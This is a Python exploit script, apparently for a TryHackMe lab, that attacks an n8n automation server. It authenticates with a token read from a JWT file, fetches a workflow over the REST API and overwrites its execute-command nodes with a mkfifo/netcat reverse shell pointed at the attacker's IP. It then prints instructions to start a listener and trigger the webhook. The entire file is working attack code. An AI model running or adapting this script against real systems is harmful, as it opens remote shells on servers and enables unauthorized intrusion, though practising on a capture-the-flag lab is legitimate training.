import json
import urllib.request

host = input("Target IP (default 10.130.154.72): ").strip()
if host == "":
    host = "10.130.154.72"

my_ip = input("Your TryHackMe tun0 IP: ").strip()
if my_ip == "":
    print("Enter your tun0 IP first")
    raise SystemExit

token = open("n8n.jwt").read().strip()
workflow_id = "dtcGODz9L699bB7f"
base = "http://" + host + ":5678"
headers = {"Cookie": "n8n-auth=" + token, "Content-Type": "application/json"}

url = base + "/rest/workflows/" + workflow_id
request = urllib.request.Request(url, headers=headers)
workflow = json.loads(urllib.request.urlopen(request).read().decode())["data"]

command = "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc " + my_ip + " 4444 > /tmp/f"

for node in workflow["nodes"]:
    if node["type"] == "n8n-nodes-base.executeCommand":
        node["parameters"]["command"] = command

body = json.dumps(workflow).encode()
request = urllib.request.Request(url, data=body, headers=headers, method="PATCH")
urllib.request.urlopen(request).read()

print("Workflow updated")
print("Start your listener with: nc -lvnp 4444")
print("Then trigger the webhook from another terminal")
print("curl -sS -X POST http://" + host + ":5678/webhook/secret-webhook -H 'Content-Type: application/json' -d '{}' ")
